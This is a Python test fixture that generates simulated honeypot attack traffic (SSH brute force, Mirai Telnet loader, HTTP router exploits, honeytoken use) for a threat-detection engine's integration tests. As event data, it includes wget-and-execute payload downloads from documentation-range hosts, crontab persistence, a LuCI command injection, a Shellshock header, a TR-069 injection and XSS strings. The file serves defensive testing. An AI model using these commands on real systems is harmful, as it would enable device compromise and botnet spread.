"""Deterministic attack traffic for the integration tests (fixed IPs, ids and timestamps).

Every event matches threat-engine/events.py validation (shared/event-schema.json).
Honeytoken secrets are the ones from threat-engine/filters.py (HONEYTOKENS).
"""

from datetime import datetime, timedelta, timezone

BASE_TIME = datetime(2026, 12, 20, 10, 0, 0, tzinfo=timezone.utc)

IP_BRUTE = "45.142.120.11"      # SSH brute force, never gets in
IP_SSH_OK = "185.220.101.5"     # SSH login + wget/chmod/crontab + file_download (sha256)
IP_HT_READ = "91.200.12.34"     # reads the decoy /etc/hostapd.conf
IP_HT_LOGIN = "77.88.21.3"      # logs in on Telnet with the decoy Wi-Fi password
IP_MIRAI = "103.77.1.9"         # Telnet Mirai echo-loader
IP_HTTP = "156.96.1.2"          # HTTP router exploit / scanner
IP_FTP = "5.188.10.20"          # FTP anonymous
IP_TARPIT = "61.177.172.1"      # TCP_RAW tarpit on 2323 and 7547

ALL_IPS = [IP_BRUTE, IP_SSH_OK, IP_HT_READ, IP_HT_LOGIN, IP_MIRAI, IP_HTTP, IP_FTP, IP_TARPIT]

SHA_LOWER = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"
SHA_UPPER = "E3B0C44298FC1C149AFBF4C8996FB92427AE41E4649B934CA495991B7852B855"
HOSTILE_FILE_NAME = '<img src=x onerror="alert(1)">.sh'
WIFI_DECOY = "w7Kq2mVx9pLz"     # filters.HONEYTOKENS: hostapd.conf -> wifi_password

PORTS = {"SSH": 22, "TELNET": 23, "FTP": 21, "HTTP": 80}


class _Builder:
    def __init__(self):
        self.events = []
        self.clock = BASE_TIME
        self.n = 0

    def add(self, ip, proto, event_type, session_id=None, target_port=None, **extra):
        self.n += 1
        self.clock += timedelta(seconds=2)
        ev = {
            "event_id": f"btest{self.n:04d}",
            "timestamp": self.clock.strftime("%Y-%m-%dT%H:%M:%S.000Z"),
            "node_id": f"{proto.lower()}-01",
            "event_type": event_type,
            "source_ip": ip,
            "source_port": 40000 + self.n,
            "target_port": target_port or PORTS.get(proto, 0),
            "protocol": proto,
        }
        if session_id:
            ev["session_id"] = session_id
        ev.update(extra)
        self.events.append(ev)
        return ev

    def login(self, ip, proto, sid, user, password, success):
        return self.add(ip, proto, "login_attempt", sid,
                        credentials={"username": user, "password": password, "success": success})

    def cmd(self, ip, proto, sid, command, url=""):
        payload = {"command": command}
        if url:
            payload["extracted_url"] = url
        return self.add(ip, proto, "command_exec", sid, payload_details=payload)


def build_events():
    """Returns the list of valid events (in send order)."""
    b = _Builder()

    # 1. SSH brute force: 6 wrong passwords for root
    sid = "s-brute"
    b.add(IP_BRUTE, "SSH", "session_start", sid)
    for pw in ["123456789", "qwerty", "letmein", "toor", "raspberry", "dragon"]:
        b.login(IP_BRUTE, "SSH", sid, "root", pw, False)
    b.add(IP_BRUTE, "SSH", "session_end", sid)

    # 2. successful SSH login + commands incl. wget/chmod, a miner probe and cron persistence
    sid = "s-sshok"
    url = "http://198.51.100.7/bins/x86"
    b.add(IP_SSH_OK, "SSH", "session_start", sid)
    b.login(IP_SSH_OK, "SSH", sid, "root", "123456", True)
    b.cmd(IP_SSH_OK, "SSH", sid, "uname -a; nproc; free -m")
    b.cmd(IP_SSH_OK, "SSH", sid, f"cd /tmp && wget {url} -O /tmp/x; chmod +x /tmp/x", url)
    b.add(IP_SSH_OK, "SSH", "file_download", sid,
          payload_details={"extracted_url": url, "sha256": SHA_LOWER, "file_name": "x86"})
    b.cmd(IP_SSH_OK, "SSH", sid, "echo '* * * * * /tmp/x' | crontab -")
    b.cmd(IP_SSH_OK, "SSH", sid, "<script>alert('xss')</script>")
    b.add(IP_SSH_OK, "SSH", "session_end", sid)

    # 3. honeytoken: one IP reads the decoy file ...
    sid = "s-htread"
    b.add(IP_HT_READ, "SSH", "session_start", sid)
    b.login(IP_HT_READ, "SSH", sid, "admin", "admin", True)
    b.cmd(IP_HT_READ, "SSH", sid, "cat /etc/hostapd.conf")
    b.add(IP_HT_READ, "SSH", "session_end", sid)
    # ... another IP logs in with the decoy secret
    sid = "s-htlogin"
    b.add(IP_HT_LOGIN, "TELNET", "session_start", sid)
    b.login(IP_HT_LOGIN, "TELNET", sid, "admin", WIFI_DECOY, False)
    b.add(IP_HT_LOGIN, "TELNET", "session_end", sid)

    # 4. Telnet Mirai echo-loader + file_download without URL (uppercase sha, hostile file name)
    sid = "s-mirai"
    url = "http://198.51.100.66/bins/mirai.arm7"
    b.add(IP_MIRAI, "TELNET", "session_start", sid)
    b.login(IP_MIRAI, "TELNET", sid, "root", "xc3511", True)
    b.cmd(IP_MIRAI, "TELNET", sid, "enable")
    b.cmd(IP_MIRAI, "TELNET", sid, "/bin/busybox ECCHI")
    b.cmd(IP_MIRAI, "TELNET", sid, "echo -ne '\\x7f\\x45\\x4c\\x46\\x01' > .d; cat .d")
    b.cmd(IP_MIRAI, "TELNET", sid, f"cd /tmp; wget {url}; chmod +x mirai.arm7; ./mirai.arm7", url)
    b.add(IP_MIRAI, "TELNET", "file_download", sid,
          payload_details={"sha256": SHA_UPPER, "file_name": HOSTILE_FILE_NAME})
    b.add(IP_MIRAI, "TELNET", "session_end", sid)

    # 5. HTTP router exploit + scanner (one keep-alive connection with a session id, one without)
    b.add(IP_HTTP, "HTTP", "http_request", "s-http",
          payload_details={"http_method": "GET",
                           "http_path": "/cgi-bin/luci/;stok=/locale?form=country&country=$(wget http://198.51.100.9/t.sh)",
                           "http_user_agent": "Mozila/5.0"})
    b.add(IP_HTTP, "HTTP", "http_request", "s-http",
          payload_details={"http_method": "GET", "http_path": "/.env", "http_user_agent": "Mozila/5.0"})
    b.add(IP_HTTP, "HTTP", "http_request", None,
          payload_details={"http_method": "GET", "http_path": "/",
                           "http_user_agent": "() { :; }; /bin/bash -c 'id'"})
    b.add(IP_HTTP, "HTTP", "http_request", None,
          payload_details={"http_method": "GET", "http_path": "/?q=<script>alert(1)</script>",
                           "http_user_agent": "<b>ua</b>"})

    # 6. FTP
    sid = "s-ftp"
    b.add(IP_FTP, "FTP", "session_start", sid)
    b.login(IP_FTP, "FTP", sid, "anonymous", "guest@example.com", True)
    b.cmd(IP_FTP, "FTP", sid, "PWD")
    b.login(IP_FTP, "FTP", sid, "admin", "ftp", False)
    b.add(IP_FTP, "FTP", "session_end", sid)

    # 7. TCP_RAW tarpit on 2323 (binary junk) and 7547 (TR-069 exploit with a link)
    b.add(IP_TARPIT, "TCP_RAW", "port_scan", "s-tarpit-2323", target_port=2323,
          payload_details={"raw_data": "\\x16\\x03\\x01\\x00\\xa5"})
    b.add(IP_TARPIT, "TCP_RAW", "port_scan", "s-tarpit-7547", target_port=7547,
          payload_details={"raw_data": "POST /UD/act?1 HTTP/1.1 <NewNTPServer1>`cd /tmp;wget http://198.51.100.5/tr`",
                           "extracted_url": "http://198.51.100.5/tr"})
    return b.events


def invalid_events():
    """Events the engine must reject (counted, never stored)."""
    good = build_events()[0]
    bad_ip = dict(good, event_id="bad0001", source_ip="999.1.1.1")
    bad_proto = dict(good, event_id="bad0002", protocol="GOPHER")
    return [bad_ip, bad_proto]


def session_ids(events):
    return sorted({e["session_id"] for e in events if e.get("session_id")})
